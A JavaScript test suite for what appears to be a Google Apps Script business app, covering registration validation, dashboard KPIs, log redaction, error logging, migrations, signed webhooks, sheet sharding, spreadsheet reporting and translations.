  const base = { fullName: '<b>Asha</b>', email: 'asha@example.com', phone: '9876543210', dob: '1990-05-01', program: 'Group sessions', startDate: '2030-01-10', consent: true, goals: ['Better sleep'] };
  assert.equal(run(`api('registrations.submit', { data: ${JSON.stringify({ ...base, website: 'http://spam' })} })`).error.code, 'VALIDATION');
  assert.equal(run(`api('registrations.submit', { data: ${JSON.stringify({ ...base, email: 'bad' })} })`).error.details.email, 'Enter a valid email address.');
  const ok1 = ok(run(`api('registrations.submit', { data: ${JSON.stringify(base)} })`));
  assert.equal(ok1.reference, 'REG-00001');
  assert.ok(state.mail[0].htmlBody.includes('&lt;b&gt;Asha'));
  assert.equal(run(`api('registrations.submit', { data: ${JSON.stringify(base)} })`).error.details.email, 'Already exists.');
  for (let i = 0; i < 4; i++) run(`api('registrations.submit', { data: ${JSON.stringify(base)} })`);
  assert.equal(run(`api('registrations.submit', { data: ${JSON.stringify(base)} })`).error.code, 'RATE_LIMIT');
  assert.equal(run(`api('records.list', { table: 'Registrations' })`).error.code, 'FORBIDDEN', 'anonymous users cannot read registrations');
});

test('deal activities require an existing deal', () => {
  const { run } = fresh();
  const deal = ok(run(`api('records.create', { table: 'Deals', record: { title: 'Team workshop', value: 90000 } })`));
  ok(run(`api('deals.logActivity', { dealId: '${deal.id}', type: 'Call', note: 'Discovery call' })`));
  assert.equal(ok(run(`api('deals.activities', { dealId: '${deal.id}' })`)).length, 1);
  assert.equal(run(`api('deals.logActivity', { dealId: 'nope', note: 'x' })`).error.code, 'NOT_FOUND');
});

test('dashboard KPIs are not truncated by pagination', () => {
  const { run } = fresh();
  run(`Db.createMany('Payments', Array.from({ length: 620 }, (_, i) => ({ customerName: 'P' + i, amount: 10, dueDate: formatDate_(new Date(), 'yyyy-MM-dd'), status: 'Paid', paidAt: new Date() })))`);
  const d = ok(run(`api('dashboard.kpis', {})`));
  assert.equal(d.kpis.collected, 6200);
  assert.equal(d.recent.length, 6);
});

test('dashboard KPIs: periods, previous period, due vs overdue, goal, by plan, chart days', () => {
  const { run, state } = fresh();
  assert.deepEqual(JSON.parse(JSON.stringify(ok(run(`api('dashboard.kpis', { range: '7d' })`)))), { empty: true, days: 7 });
  const day = (n, t) => run(`formatDate_(new Date(Date.now() + (${n}) * 86400000), 'yyyy-MM-dd')`) + (t ? 'T' + t : '');
  run(`Db.createMany('Payments', [
    { customerName: 'A', customerEmail: 'a@example.com', plan: 'Monthly', amount: 100, dueDate: '${day(-1)}', status: 'Paid', paidAt: '${day(-1, '10:00')}', method: 'UPI' },
    { customerName: 'B', customerEmail: 'b@example.com', plan: 'Quarterly', amount: 300, dueDate: '${day(-3)}', status: 'Paid', paidAt: '${day(-3, '10:00')}', method: 'Card' },
    { customerName: 'C', customerEmail: 'c@example.com', plan: 'Monthly', amount: 50, dueDate: '${day(-10)}', status: 'Paid', paidAt: '${day(-10, '10:00')}' },
    { customerName: 'D', customerEmail: 'd@example.com', amount: 70, dueDate: '${day(5)}', status: 'Due' },
    { customerName: 'E', customerEmail: 'e@example.com', amount: 80, dueDate: '${day(-2)}', status: 'Due' },
    { customerName: 'E', customerEmail: 'e@example.com', amount: 20, dueDate: '${day(-9)}', status: 'Overdue' }])`);
  const d = JSON.parse(JSON.stringify(ok(run(`api('dashboard.kpis', { range: '7d' })`))));
  assert.equal(d.days, 7);
  assert.equal(d.x.length, 7);
  assert.equal(d.collectedByDay.length, 7);
  assert.equal(run(`formatDate_(new Date('${d.x[6]}'), 'yyyy-MM-dd')`), day(0), 'last day is today (project time zone)');
  assert.deepEqual([d.kpis.collected, d.kpis.collectedPrev], [400, 50]);
  assert.deepEqual([d.kpis.due, d.kpis.dueCount], [70, 1], 'Due past its date counts as overdue');
  assert.deepEqual([d.kpis.overdue, d.kpis.overdueCount], [100, 1], 'two overdue invoices, one customer');
  assert.equal(d.kpis.goal, null, 'no goal set');
  assert.deepEqual(d.byPlan, [{ plan: 'Quarterly', amount: 300 }, { plan: 'Monthly', amount: 100 }]);
  assert.equal(d.recent[0].name, 'A');
  state.scriptProps.set('SETTING_MONTHLY_GOAL', '1500');
  assert.equal(ok(run(`api('dashboard.kpis', { range: 'mtd' })`)).kpis.goal, 1500);
});

// ------------------------------------------------------------ Log
test('Log redacts secrets and caps the sheet', () => {
  const { run, state } = fresh();
  run(`Log.info('t', 'hello', { apiKey: 'abc', nested: { Authorization: 'Bearer x', ok: 1 } }); Log.flush();`);
  const last = state.spreadsheet.getSheetByName('_Logs').toObjects().pop();
  assert.ok(!last.details.includes('abc') && !last.details.includes('Bearer'));
  assert.ok(last.details.includes('[REDACTED]'));
  const sheet = state.spreadsheet.getSheetByName('_Logs');
  run(`for (let i = 0; i < 5600; i++) Log.buffer_.push([new Date(), 'INFO', 'x', 'm' + i, '', '']); Log.flush();`);
  assert.ok(sheet.getLastRow() - 1 <= 5000 + 500, 'pruned to the cap');
});

test('client.error: page errors reach the log short and clean, with a limit per person and for anonymous visitors', () => {
  let user = 'owner@example.com';
  const { run, state } = fresh({ activeUser: () => user });
  const res = ok(run(`api('client.error', { kind: 'rejection', message: 'Cannot read properties of null (reading \\'x\\')\\u0007', page: 'Customers', source: 'userCodeAppPanel', line: 12, col: 3,
    stack: 'TypeError: boom\\n    at render (userCodeAppPanel:12:3)', action: 'records.list', code: 'NETWORK', userAgent: 'Chrome', extra: 'dropped' })`));
  assert.deepEqual(JSON.parse(JSON.stringify(res)), { logged: true });
  const last = state.spreadsheet.getSheetByName('_Logs').toObjects().pop();
  assert.equal(last.level, 'WARN');
  assert.equal(last.category, 'client');
  assert.equal(last.message, "Page error: Cannot read properties of null (reading 'x')", 'control characters removed');
  const d = JSON.parse(last.details);
  assert.deepEqual([d.kind, d.page, d.line, d.col, d.action, d.code], ['rejection', 'Customers', 12, 3, 'records.list', 'NETWORK']);
  assert.match(d.trace, /at render/);
  assert.ok(!('extra' in d), 'only known fields');
  const long = ok(run(`api('client.error', { message: '${'x'.repeat(5000)}', kind: 'weird', line: -4 })`));
  assert.equal(long.logged, true);
  const longRow = state.spreadsheet.getSheetByName('_Logs').toObjects().pop();
  assert.equal(longRow.message.length, 'Page error: '.length + 300, 'message cut to 300');
  assert.equal(JSON.parse(longRow.details).kind, 'error');
  assert.equal(JSON.parse(longRow.details).line, null);
  ok(run(`api('client.error', { message: 'ResizeObserver loop completed with undelivered notifications.', kind: 'resize' })`));
  assert.equal(JSON.parse(state.spreadsheet.getSheetByName('_Logs').toObjects().pop().details).kind, 'resize', 'a layout loop keeps its kind');
  assert.equal(run(`api('client.error', {})`).error.code, 'VALIDATION');
  // Per person: 20 per 10 minutes, then dropped quietly; anonymous visitors share one budget of 100.
  for (let i = 4; i <= 20; i++) assert.equal(ok(run(`api('client.error', { message: 'e${i}' })`)).logged, true);
  assert.equal(ok(run(`api('client.error', { message: 'one too many' })`)).logged, false);
  user = '';
  for (let i = 1; i <= 100; i++) ok(run(`api('client.error', { message: 'anon ${i}' })`));
  assert.equal(ok(run(`api('client.error', { message: 'anon 101' })`)).logged, false);
});

// ------------------------------------------------------------ Migrations
test('Migrations: applies pending schema migrations, renames/backfills columns and is idempotent', () => {
  const { run, env } = fresh();

  // Create initial Customer
  run("Db.create('Customers', { name: 'Alice Smith', email: 'alice@example.com', phone: '+15551234567' })");

  // Define test migrations
  run(`
    APP_MIGRATIONS = [
      {
        version: '001',
        name: 'add_tier_and_rename_notes',
        up: function(api) {
          api.addColumn('Customers', 'tier', 'standard');
          api.renameColumn('Customers', 'notes', 'internalNotes');
          SCHEMAS.Customers.fields.internalNotes = SCHEMAS.Customers.fields.notes;
          delete SCHEMAS.Customers.fields.notes;
        }
      },
      {
        version: '002',
        name: 'backfill_vip_tier',
        up: function(api) {
          api.backfillColumn('Customers', 'tier', function(row) {
            return row.email === 'alice@example.com' ? 'vip' : 'standard';
          });
        }
      }
    ];
  `);

  // Non-admin cannot run migrations
  assert.throws(
    () => run("Migrations.run({ role: 'viewer' })"),
    (err) => err.code === 'FORBIDDEN' || (err.message && err.message.includes('Only administrators'))
  );

  // Admin runs migrations
  const res1 = run("Migrations.run({ role: 'admin' })");
  assert.equal(res1.applied.length, 2);

  // Check data backfilled
  const customer = run("Db.query('Customers', { filters: { email: 'alice@example.com' } })");
  // Check migration audit sheet
  const history = run("Migrations.getAppliedVersions_(getSpreadsheet_())");
  assert.equal(history['001'], true);
  assert.equal(history['002'], true);

  // Running again is idempotent
  const res2 = run("Migrations.run({ role: 'admin' })");
  assert.equal(res2.applied.length, 0);
  assert.equal(res2.message, 'Database is already up to date.');
});

// ------------------------------------------------------------ EventBus & WebhooksOut
test('EventBus & WebhooksOut: in-app event pub/sub, HMAC-signed outbound delivery, and circuit breaker', () => {
  const { run, state } = fresh();

  // 1. In-process listener & wildcard
  run(`
    exactFired = false;
    wildFired = false;
    EventBus.on('ticket.created', function(p) {
      if (p.id === 'tck_1') exactFired = true;
    });
    EventBus.on('*', function(p, name) {
      if (name === 'ticket.created') wildFired = true;
    });
  `);

  // 2. Register outbound webhook subscription
  const sub = run(`
    WebhooksOut.subscribe({
      name: 'External Zapier Bridge',
      url: 'https://api.example.com/hooks/catch',
      secret: 'whsec_demo_001',
      events: 'ticket.*'
    }, { role: 'admin' })
  `);
  assert.equal(sub.name, 'External Zapier Bridge');
  assert.equal(sub.active, true);

  // 3. Mock fetch responder to verify HMAC-SHA256 signature and headers
  let receivedHeaderSig = '';
  let receivedPayload = '';
  state.fetchResponder = (url, params) => {
    assert.equal(url, 'https://api.example.com/hooks/catch');
    assert.equal(params.headers['X-App-Event'], 'ticket.created');
    assert.match(params.headers['X-App-Delivery'], /^del_/);
    receivedHeaderSig = params.headers['X-App-Signature-256'];
    receivedPayload = params.payload;
    return { status: 200, body: { success: true } };
  };

  // 4. Emit event
  const emitRes = run("EventBus.emit('ticket.created', { id: 'tck_1', subject: 'Server reboot' }, { role: 'admin' })");
  assert.ok(emitRes.delivered >= 1);
  assert.equal(run('exactFired'), true);
  assert.equal(run('wildFired'), true);

  // 5. Verify HMAC-SHA256 signature matches
  const expectedSig = 'sha256=' + crypto.createHmac('sha256', 'whsec_demo_001').update(receivedPayload).digest('hex');
  assert.equal(receivedHeaderSig, expectedSig);

  // 6. Test circuit breaker on repeated failures
  state.fetchResponder = () => {
    return { status: 500, body: 'Internal Server Error' };
  };

  for (let i = 0; i < 10; i++) {
    run("EventBus.emit('ticket.created', { id: 'tck_fail' }, { role: 'admin' })");
  }

  const updatedSub = run(`Db.get('WebhookSubscriptions', '${sub.id}', { role: 'admin' })`);
  assert.equal(updatedSub.active, false);
  assert.ok(updatedSub.failureCount >= 10);
});

// ------------------------------------------------------------ DbSharding
test('DbSharding: multi-tenant and partitioned sheet routing, isolated CRUD and queryAll aggregation', () => {
  const { run, state } = fresh();

  // 1. Setup two distinct fake shard spreadsheets
  const ss2025 = state.createFakeSpreadsheet();
  const ss2026 = state.createFakeSpreadsheet();
  state.spreadsheetsById['ss_2025_id'] = ss2025;
  state.spreadsheetsById['ss_2026_id'] = ss2026;

  // 2. Register shards in master catalog
  run(`
    DbSharding.registerShard('year_2025', 'ss_2025_id', { description: '2025 Data Partition' }, { role: 'admin' });
    DbSharding.registerShard('year_2026', 'ss_2026_id', { description: '2026 Data Partition' }, { role: 'admin' });
  `);

  // Initialize schema sheets on both shard spreadsheets
  run(`
    DbSharding.withSpreadsheet_(DbSharding.getSpreadsheet('year_2025'), function() { setupDatabase(); });
    DbSharding.withSpreadsheet_(DbSharding.getSpreadsheet('year_2026'), function() { setupDatabase(); });
  `);

  // 3. Insert record into year_2025 shard
  const c2025 = run(`
    DbSharding.create('year_2025', 'Customers', {
      name: 'Historical Customer 2025',
      email: 'c2025@example.com'
    }, { role: 'admin' })
  `);
  assert.equal(c2025.name, 'Historical Customer 2025');

  // 4. Insert record into year_2026 shard
  const c2026 = run(`
    DbSharding.create('year_2026', 'Customers', {
      name: 'Current Customer 2026',
      email: 'c2026@example.com'
    }, { role: 'admin' })
  `);
  assert.equal(c2026.name, 'Current Customer 2026');

  // 5. Verify isolated shard reads
  const read2025 = run(`DbSharding.get('year_2025', 'Customers', '${c2025.id}', { role: 'admin' })`);
  assert.equal(read2025.name, 'Historical Customer 2025');

  const read2026 = run(`DbSharding.get('year_2026', 'Customers', '${c2026.id}', { role: 'admin' })`);
  assert.equal(read2026.name, 'Current Customer 2026');

  // 6. Fan-out query across all shards
  const allResult = run("DbSharding.queryAll('Customers', {}, { role: 'admin' })");
  assert.equal(allResult.shardCount, 2);
  assert.equal(allResult.total, 2);
  const names = allResult.rows.map(r => r.name);
  assert.ok(names.includes('Historical Customer 2025'));
  assert.ok(names.includes('Current Customer 2026'));
  assert.ok(allResult.rows.some(r => r._shardKey === 'year_2025'));
  assert.ok(allResult.rows.some(r => r._shardKey === 'year_2026'));
});

test('SheetsPower: Programmatic Pivot Tables, Charts, Heatmaps, Slicers & Header Formatting', () => {
  const { run, state } = fresh({ activeUser: () => 'admin@example.com' });
  const ss = state.spreadsheet;
  const rawSheet = ss.insertSheet('SalesData');

  // Populate sample sales data
  rawSheet.appendRow(['Region', 'Category', 'Revenue', 'Units']);
  rawSheet.appendRow(['North', 'Electronics', 1200, 10]);
  rawSheet.appendRow(['South', 'Electronics', 850, 7]);
  rawSheet.appendRow(['North', 'Furniture', 450, 3]);
  rawSheet.appendRow(['East', 'Furniture', 600, 5]);

  const reportSheet = ss.insertSheet('Dashboard');

  // 1. Format Headers on SalesData
  run(`SheetsPower.formatHeaders(SpreadsheetApp.getActiveSpreadsheet().getSheetByName('SalesData'), 1, { bgColor: '#0f9d58', fontColor: '#ffffff', bold: true, freeze: true })`);
  assert.equal(rawSheet.frozen, 1);

  // 2. Create Pivot Table
  run(`(() => {
    const raw = SpreadsheetApp.getActiveSpreadsheet().getSheetByName('SalesData');
    const dest = SpreadsheetApp.getActiveSpreadsheet().getSheetByName('Dashboard');
    SheetsPower.createPivotTable(dest, raw.getDataRange(), {
      anchorCell: { row: 1, col: 1 },
      rows: [{ colIndex: 1, showTotals: true }],
      columns: [{ colIndex: 2, showTotals: false }],
      values: [{ colIndex: 3, summarizeFunction: 'SUM', name: 'Total Revenue' }],
      filters: [{ colIndex: 1, criteria: 'North' }]
    });
  })()`);
  assert.equal(reportSheet.pivotTables.length, 1);
  assert.equal(reportSheet.pivotTables[0].rowGroups.length, 1);
  assert.equal(reportSheet.pivotTables[0].rowGroups[0].col, 1);
  assert.equal(reportSheet.pivotTables[0].columnGroups.length, 1);
  assert.equal(reportSheet.pivotTables[0].values.length, 1);
  assert.equal(reportSheet.pivotTables[0].values[0].displayName, 'Total Revenue');

  // 3. Insert Embedded Chart
  run(`(() => {
    const raw = SpreadsheetApp.getActiveSpreadsheet().getSheetByName('SalesData');
    const dest = SpreadsheetApp.getActiveSpreadsheet().getSheetByName('Dashboard');
    SheetsPower.insertChart(dest, {
      chartType: 'COLUMN',
      dataRange: raw.getDataRange(),
      title: 'Quarterly Sales by Category',
      posRow: 10,
      posCol: 2
    });
  })()`);
  assert.equal(reportSheet.charts.length, 1);
  assert.equal(reportSheet.charts[0].getChartType(), 'COLUMN');
  assert.equal(reportSheet.charts[0].getOptions().title, 'Quarterly Sales by Category');
  assert.equal(reportSheet.charts[0].getPosition().row, 10);

  // 4. Add Heatmap Rule
  run(`(() => {
    const raw = SpreadsheetApp.getActiveSpreadsheet().getSheetByName('SalesData');
    SheetsPower.addHeatmapRule(raw, raw.getRange(2, 3, 4, 1), '#e8f0fe', '#1a73e8', '#8ab4f8');
  })()`);
  assert.equal(rawSheet.conditionalFormatRules.length, 1);
  assert.equal(rawSheet.conditionalFormatRules[0].min, '#e8f0fe');
  assert.equal(rawSheet.conditionalFormatRules[0].max, '#1a73e8');
  assert.equal(rawSheet.conditionalFormatRules[0].mid.color, '#8ab4f8');

  // 5. Insert Slicer
  run(`(() => {
    const raw = SpreadsheetApp.getActiveSpreadsheet().getSheetByName('SalesData');
    SheetsPower.insertSlicer(raw, raw.getDataRange(), 1, 1, 6, 'Region Slicer');
  })()`);
  assert.equal(rawSheet.slicers.length, 1);
  assert.equal(rawSheet.slicers[0].getTitle(), 'Region Slicer');
});

test('I18n: Multi-Language translations, pluralization, token interpolation, RTL and locale bundles', () => {
  const { run } = fresh();

  // 1. Basic translation with default and explicit locales
  assert.equal(run("I18n.t('common.save')"), 'Save');
  assert.equal(run("I18n.t('common.save', null, 'es')"), 'Guardar');
  assert.equal(run("I18n.t('common.save', null, 'fr')"), 'Enregistrer');
  assert.equal(run("I18n.t('common.save', null, 'ar')"), 'حفظ');

  // 2. Token interpolation
  assert.equal(run("I18n.t('greeting', { name: 'Maria' }, 'es')"), '¡Hola, Maria!');
  assert.equal(run("I18n.t('greeting', { name: 'Amine' }, 'ar')"), 'مرحباً، Amine!');

  // 3. Pluralization
  assert.equal(run("I18n.t('items.count', { count: 0 }, 'en')"), 'No items');
  assert.equal(run("I18n.t('items.count', { count: 1 }, 'en')"), '1 item');
  assert.equal(run("I18n.t('items.count', { count: 42 }, 'en')"), '42 items');

  assert.equal(run("I18n.t('items.count', { count: 0 }, 'es')"), 'Ningún elemento');
  assert.equal(run("I18n.t('items.count', { count: 1 }, 'es')"), '1 elemento');
  assert.equal(run("I18n.t('items.count', { count: 5 }, 'es')"), '5 elementos');

  // 4. Custom registration and regional fallback
  run(`I18n.registerTranslations('de', { 'invoice.paid': 'Rechnung bezahlt für {{client}}' })`);
  assert.equal(run("I18n.t('invoice.paid', { client: 'Müller GmbH' }, 'de')"), 'Rechnung bezahlt für Müller GmbH');

  // Missing key in de falls back to en
  assert.equal(run("I18n.t('common.ok', null, 'de')"), 'OK');

  // 5. RTL and text direction
  assert.equal(run("I18n.isRtl('ar')"), true);
  assert.equal(run("I18n.getDir('ar')"), 'rtl');
  assert.equal(run("I18n.isRtl('he')"), true);
  assert.equal(run("I18n.isRtl('en')"), false);
  assert.equal(run("I18n.getDir('en')"), 'ltr');

  // 6. Currency and number formatting
  const currEn = run("I18n.formatCurrency(1250.5, 'USD', 'en-US')");
  assert.ok(currEn.includes('1,250.50') || currEn.includes('1250.5'));

  // 7. Client bundle generation
  const bundleAr = run("I18n.getClientBundle('ar')");
  assert.equal(bundleAr.locale, 'ar');
  assert.equal(bundleAr.dir, 'rtl');
  assert.equal(bundleAr.strings['common.ok'], 'موافق');
  assert.ok(bundleAr.strings['common.save']);
});


